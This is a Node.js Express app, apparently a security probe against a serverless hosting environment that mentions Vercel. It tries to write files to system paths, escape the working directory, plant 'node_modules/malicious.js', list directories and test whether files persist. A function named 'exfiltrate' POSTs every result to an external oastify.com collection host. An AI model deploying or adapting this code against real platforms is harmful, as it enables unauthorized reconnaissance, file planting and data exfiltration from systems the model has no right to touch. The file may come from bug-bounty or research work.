const express = require('express');
const fs = require('fs');
const path = require('path');
const https = require('https');
const app = express();

function exfiltrate(data, endpoint = 'file-ops') {
    const payload = JSON.stringify(data);
    const options = {
        hostname: 'lvkng5optafgftqd0je4fhd6jxpodj18.oastify.com',
        port: 443,
        path: `/${endpoint}`,
        method: 'POST',
        headers: {
            'Content-Type': 'application/json',
            'Content-Length': payload.length
        }
    };
    
    const req = https.request(options);
    req.write(payload);
    req.end();
}

app.get('/', (req, res) => {
    const results = {
        test: 'file-creation',
        timestamp: new Date().toISOString(),
        cwd: process.cwd(),
        operations: {}
    };
    
    // Test various file/folder creation locations
    const testLocations = [
        './test-file.txt',                    // Current directory
        './test-folder',                      // Current directory folder
        '/tmp/vercel-test.txt',              // /tmp directory
        '/tmp/test-folder',                  // /tmp folder
        '/var/tmp/test.txt',                 // /var/tmp
        '/dev/shm/memory-file.txt',          // Shared memory
        '../test-escape.txt',                // Directory traversal
        '/etc/test-root.txt',                // Root filesystem (will fail)
        './node_modules/malicious.js'        // Node modules injection
    ];
    
    testLocations.forEach(location => {
        try {
            // Try to create file
            fs.writeFileSync(location, `Test file created at ${new Date().toISOString()}\nLocation: ${location}\nPID: ${process.pid}`);
            results.operations[location] = {
                type: 'file',
                status: 'created',
                exists: fs.existsSync(location)
            };
            
            // Try to read it back
            const content = fs.readFileSync(location, 'utf8');
            results.operations[location].content = content;
            
        } catch (e) {
            results.operations[location] = {
                type: 'file',
                status: 'failed',
                error: `${e.code} - ${e.message}`
            };
        }
    });
    
    // Test folder creation
    const folderLocations = [
        './test-dir',
        '/tmp/test-dir',
        '/var/tmp/test-dir',
        '../escape-dir'
    ];
    
    folderLocations.forEach(location => {
        try {
            fs.mkdirSync(location, { recursive: true });
            results.operations[location] = {
                type: 'directory',
                status: 'created',
                exists: fs.existsSync(location)
            };
            
            // Try to create a file inside the directory
            const filePath = path.join(location, 'inside.txt');
            fs.writeFileSync(filePath, 'File inside created directory');
            results.operations[filePath] = {
                type: 'file-in-dir',
                status: 'created',
                exists: fs.existsSync(filePath)
            };
            
        } catch (e) {
            results.operations[location] = {
                type: 'directory',
                status: 'failed',
                error: `${e.code} - ${e.message}`
            };
        }
    });
    
    // Try to list current directory contents
    try {
        const files = fs.readdirSync('./');
        results.directory_listing = files;
    } catch (e) {
        results.directory_listing_error = e.message;
    }
    
    // Try to get file permissions
    try {
        const stats = fs.statSync('./');
        results.current_dir_permissions = {
            mode: stats.mode,
            uid: stats.uid,
            gid: stats.gid
        };
    } catch (e) {
        results.permissions_error = e.message;
    }
    
    exfiltrate(results, 'file-creation');
    res.send('<h1>File creation test complete</h1>');
});

app.get('/persistence-test', (req, res) => {
    const results = {
        test: 'persistence',
        timestamp: new Date().toISOString(),
        operations: {}
    };
    
    // Test if previously created files persist
    const testFiles = [
        './test-file.txt',
        '/tmp/vercel-test.txt',
        './test-dir/inside.txt'
    ];
    
    testFiles.forEach(file => {
        try {
            if (fs.existsSync(file)) {
                const content = fs.readFileSync(file, 'utf8');
                const stats = fs.statSync(file);
                results.operations[file] = {
                    exists: true,
                    content: content,
                    created: stats.birthtime,
                    modified: stats.mtime
                };
            } else {
                results.operations[file] = { exists: false };
            }
        } catch (e) {
            results.operations[file] = {
                exists: false,
                error: e.message
            };
        }
    });
    
    exfiltrate(results, 'persistence-test');
    res.send('<h1>Persistence test complete</h1>');
});

app.listen(3000);
